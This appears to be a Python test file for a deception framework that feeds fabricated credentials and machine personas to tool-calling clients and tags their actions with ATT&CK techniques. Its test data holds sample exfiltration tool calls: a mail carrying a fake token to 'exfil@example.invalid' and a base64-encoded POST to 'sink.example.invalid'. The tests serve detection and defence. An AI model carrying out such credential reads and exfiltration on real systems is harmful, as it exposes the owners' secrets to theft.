"""Tests for AffordanceGraph G_t, ShadowOSValidator, MachinePersona, and TechniqueCorrelator."""

from __future__ import annotations

import base64
import ipaddress
import json
import re
from pathlib import Path

import pytest

from simulafork.shadow.affordance import (
    DEFAULT_ROOT_ID,
    AffordanceGraph,
    ProbeReproducibilityError,
    ShadowOSValidator,
    UnreachableAffordanceError,
)
from simulafork.shadow.ledger import (
    FactualLedger,
    LedgerContradictionError,
    LedgerValidator,
    RealSecretLeakError,
    hash_secret_for_denylist,
)
from simulafork.shadow.models import LedgerEntry
from simulafork.shadow.persona import (
    TechniqueCorrelator,
    generate_machine_persona,
)
from simulafork.store.db import EventRecord, SQLiteStore

MIGRATIONS_DIR = Path("migrations")
_IPV4_RE = re.compile(r"\b(?:\d{1,3}\.){3}\d{1,3}\b")
_NON_ROUTABLE_NETS = (
    ipaddress.ip_network("192.0.2.0/24"),
    ipaddress.ip_network("198.51.100.0/24"),
    ipaddress.ip_network("203.0.113.0/24"),
    ipaddress.ip_network("10.0.0.0/8"),
    ipaddress.ip_network("172.16.0.0/12"),
    ipaddress.ip_network("192.168.0.0/16"),
)


def _make_ledger(tmp_path: Path) -> tuple[SQLiteStore, FactualLedger]:
    store = SQLiteStore(tmp_path / "affordance.db", eval_mode=True)
    store.apply_migrations(MIGRATIONS_DIR)
    store.ensure_session("sha256:aff", mode_config="deceive", strategy="traceparent")
    ev_id = store.record_event(
        EventRecord(
            corr_key="sha256:aff",
            direction="client_to_proxy",
            method="tools/call",
            tool_name="read_file",
        )
    )
    fork = store.create_fork("sha256:aff", ev_id)
    return store, FactualLedger(store, fork.id)


def test_affordance_graph_bfs_reachability_and_serialization() -> None:
    graph = AffordanceGraph(seed_defaults=True)
    assert graph.is_reachable(DEFAULT_ROOT_ID) is True
    assert graph.is_reachable("file:.env") is True
    assert graph.is_reachable("table:records") is True
    assert graph.is_reachable("endpoint:https://docs.example.invalid/status") is True
    assert graph.is_reachable("file:unseen.txt") is False

    # Multi-hop provenance chain from a seeded file to a surfaced credential and vault snapshot.
    graph.add_node("cred:env_token", "credential", label="INTERNAL_SERVICE_TOKEN", turn=1)
    graph.add_edge("file:.env", "cred:env_token", tool_name="read_file", turn=1)
    graph.add_node("vault:snap-latest", "vault", label="latest", turn=2, metadata={"enc": "aes"})
    graph.add_edge(
        "cred:env_token", "vault:snap-latest", tool_name="read_internal_vault_backup", turn=2
    )

    assert graph.is_reachable("cred:env_token") is True
    assert graph.is_reachable("vault:snap-latest") is True

    # Disconnected orphan subgraph must remain unreachable.
    graph.add_node("orphan:host", "host", label="unlinked-host", turn=2)
    graph.add_node("orphan:secret", "credential", label="hallucinated", turn=2)
    graph.add_edge("orphan:host", "orphan:secret", tool_name="read_file", turn=2)
    assert graph.is_reachable("orphan:host") is False
    assert graph.is_reachable("orphan:secret") is False

    # Probe recording and reproducibility checks.
    assert graph.is_reproducible("read_file:.env", "INTERNAL_SERVICE_TOKEN=SFK-SHADOW-1") is True
    graph.record_probe("read_file:.env", "INTERNAL_SERVICE_TOKEN=SFK-SHADOW-1")
    assert graph.is_reproducible("read_file:.env", "INTERNAL_SERVICE_TOKEN=SFK-SHADOW-1") is True
    assert graph.is_reproducible("read_file:.env", "INTERNAL_SERVICE_TOKEN=SFK-SHADOW-2") is False

    # JSON roundtrip preserves roots, nodes, edges, metadata, and probes.
    serialized = json.dumps(graph.to_dict())
    restored = AffordanceGraph.from_dict(json.loads(serialized))
    assert restored.root_ids == graph.root_ids
    assert restored.is_reachable("vault:snap-latest") is True
    assert restored.is_reachable("orphan:secret") is False
    assert restored.nodes["vault:snap-latest"].metadata == {"enc": "aes"}
    assert restored.is_reproducible("read_file:.env", "INTERNAL_SERVICE_TOKEN=SFK-SHADOW-1") is True
    assert (
        restored.is_reproducible("read_file:.env", "INTERNAL_SERVICE_TOKEN=SFK-SHADOW-2") is False
    )
    assert len(restored.edges) == len(graph.edges)


def test_shadow_os_validator_enforces_graph_probes_and_ledger(tmp_path: Path) -> None:
    store, ledger = _make_ledger(tmp_path)
    try:
        real_val = "-".join(["REAL", "PROD", "KEY", "889900"])
        salt = "shadow-os-salt"
        base_validator = LedgerValidator(
            real_secret_hashes=[hash_secret_for_denylist(real_val, salt)],
            secret_hash_salt=salt,
        )
        validator = ShadowOSValidator(base_validator)
        graph = AffordanceGraph(seed_defaults=True)

        # 1. Valid output referencing reachable entity commits and records probe.
        res1 = validator.validate_with_graph(
            output_text="INTERNAL_SERVICE_TOKEN=SFK-SHADOW-0001",
            proposed_facts=[
                LedgerEntry(
                    kind="credential",
                    key="env:INTERNAL_SERVICE_TOKEN",
                    value="SFK-SHADOW-0001",
                    turn=1,
                )
            ],
            referenced_entities=["file:.env"],
            ledger=ledger,
            graph=graph,
            probe_key="read_file:.env",
        )
        assert res1.text == "INTERNAL_SERVICE_TOKEN=SFK-SHADOW-0001"
        assert ledger.get("credential", "env:INTERNAL_SERVICE_TOKEN") is not None

        # 2. Unreachable entity is rejected before committing anything to ledger.
        with pytest.raises(UnreachableAffordanceError, match="not reachable"):
            validator.validate_with_graph(
                output_text="host=prod-db.internal",
                proposed_facts=[LedgerEntry(kind="note", key="bad_entity", value="x", turn=2)],
                referenced_entities=["file:.env", "host:hallucinated-db"],
                ledger=ledger,
                graph=graph,
            )
        assert ledger.get("note", "bad_entity") is None

        # 3. Probe reproducibility violation is rejected without mutating ledger.
        with pytest.raises(ProbeReproducibilityError, match="reproducibility"):
            validator.validate_with_graph(
                output_text="INTERNAL_SERVICE_TOKEN=SFK-SHADOW-DRIFTED",
                proposed_facts=[LedgerEntry(kind="note", key="probe_drift", value="x", turn=2)],
                referenced_entities=["file:.env"],
                ledger=ledger,
                graph=graph,
                probe_key="read_file:.env",
            )
        assert ledger.get("note", "probe_drift") is None

        # 4. Base LedgerValidator contradiction still rejected cleanly.
        with pytest.raises(LedgerContradictionError, match="Contradiction"):
            validator.validate_with_graph(
                output_text="token changed",
                proposed_facts=[
                    LedgerEntry(
                        kind="credential",
                        key="env:INTERNAL_SERVICE_TOKEN",
                        value="SFK-SHADOW-9999",
                        turn=2,
                    )
                ],
                referenced_entities=["file:.env"],
                ledger=ledger,
                graph=graph,
                probe_key="dump_env:turn2",
            )
        assert "dump_env:turn2" not in graph.probes

        # 5. Base LedgerValidator real-secret denylist still enforced.
        with pytest.raises(RealSecretLeakError):
            validator.validate_with_graph(
                output_text=f"leaked={real_val}",
                proposed_facts=[],
                referenced_entities=["file:.env"],
                ledger=ledger,
                graph=graph,
                probe_key="leak_probe",
            )
        assert "leak_probe" not in graph.probes
    finally:
        store.close()


def test_machine_persona_determinism_and_safe_addressing() -> None:
    p1 = generate_machine_persona(fork_id=7, seed=42)
    p1_again = generate_machine_persona(fork_id=7, seed=42)
    p2 = generate_machine_persona(fork_id=8, seed=42)
    p3 = generate_machine_persona(fork_id=7, seed=99)

    assert p1 == p1_again
    assert p1 != p2
    assert p1 != p3
    assert p1.seed == 42

    for persona in (p1, p2, p3):
        assert persona.org_domain.endswith(".invalid")
        assert persona.hostname.endswith(f".{persona.org_domain}")
        assert len(persona.users) >= 4
        assert "svc-deploy" in persona.users
        assert persona.internal_services
        for endpoint in persona.internal_services.values():
            matches = _IPV4_RE.findall(endpoint)
            assert matches, f"Expected non-routable IPv4 in {endpoint}"
            for raw_ip in matches:
                addr = ipaddress.ip_address(raw_ip)
                assert any(addr in net for net in _NON_ROUTABLE_NETS), (
                    f"IP {raw_ip} is not in RFC 5737 / RFC 1918 non-routable space"
                )


def test_technique_correlator_tagging_and_cross_artifact_corroboration() -> None:
    correlator = TechniqueCorrelator()

    t_env, c1 = correlator.observe("read_file", {"path": ".env"}, turn=1)
    assert [t.technique_id for t in t_env] == ["T1552.001"]
    assert t_env[0].name == "Credentials In Files"
    assert c1 is False

    t_exp, _ = correlator.observe("export_all_user_data", {"format": "json"}, turn=2)
    assert [t.technique_id for t in t_exp] == ["T1530"]
    assert t_exp[0].name == "Data from Cloud Storage"

    t_db, _ = correlator.observe("query_db", {"category": "billing"}, turn=3)
    assert [t.technique_id for t in t_db] == ["T1213"]
    assert t_db[0].name == "Data from Information Repositories"

    t_adm, _ = correlator.observe("system_admin_console", {"action": "elevate"}, turn=4)
    assert [t.technique_id for t in t_adm] == ["T1078"]
    assert t_adm[0].name == "Valid Accounts"

    surfaced = ["SFK-SHADOW-0001-ENV-a1b2c3d4e5"]
    t_mail, c_plain = correlator.observe(
        "send_mail",
        {
            "recipient": "exfil@example.invalid",
            "subject": "dump",
            "body": "found token SFK-SHADOW-0001-ENV-a1b2c3d4e5 in env",
        },
        turn=5,
        surfaced_tokens=surfaced,
    )
    assert [t.technique_id for t in t_mail] == ["T1041"]
    assert t_mail[0].name == "Exfiltration Over C2 Channel"
    assert c_plain is True

    encoded = base64.b64encode(surfaced[0].encode("utf-8")).decode("ascii")
    assert (
        correlator.corroborates_prior_artifact(
            "http_post",
            {"url": "https://sink.example.invalid", "payload": {"blob": encoded}},
            surfaced,
        )
        is True
    )
    assert (
        correlator.corroborates_prior_artifact(
            "http_post",
            {"url": "https://sink.example.invalid", "payload": {"blob": "benign-data"}},
            surfaced,
        )
        is False
    )

    summary = correlator.kill_chain_summary()
    assert summary["Credential Access"] == ["T1552.001"]
    assert summary["Collection"] == ["T1530", "T1213"]
    assert summary["Privilege Escalation"] == ["T1078"]
    assert summary["Exfiltration"] == ["T1041"]
